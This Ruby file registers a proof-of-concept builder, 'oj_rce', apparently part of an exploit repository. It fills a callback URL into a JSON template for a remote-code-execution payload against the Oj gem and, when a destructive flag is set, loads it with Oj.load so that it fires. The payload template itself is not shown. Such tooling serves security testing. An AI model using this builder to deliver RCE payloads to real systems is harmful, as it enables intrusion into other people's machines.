# Script PoC builder for Oj-based PoCs in the repo.
PocRegistry.register('oj_rce') do |payload|
  repo_root = File.expand_path(File.join(__dir__, '..'))
  path = File.join(repo_root, 'oj', '3.3', 'oj-rce-ruby-3.3.json')
  raise "Template not found: #{path}" unless File.exist?(path)
  template = File.read(path)

  out = template.gsub('{CALLBACK_URL}', payload.to_s)

  if $ALLOW_DESTRUCTIVE
    begin
      require 'oj'
      # If the PoC expects to be loaded by Oj, the PoC author may want to call Oj.load here.
      parsed = Oj.load(out) rescue nil
      parsed ? parsed.to_s : out
    rescue LoadError
      warn "oj_rce: oj gem not installed; returning raw template"
      out
    rescue => e
      warn "oj_rce: destructive parse failed: #{e.class}: #{e}"
      out
    end
  else
    out
  end
end
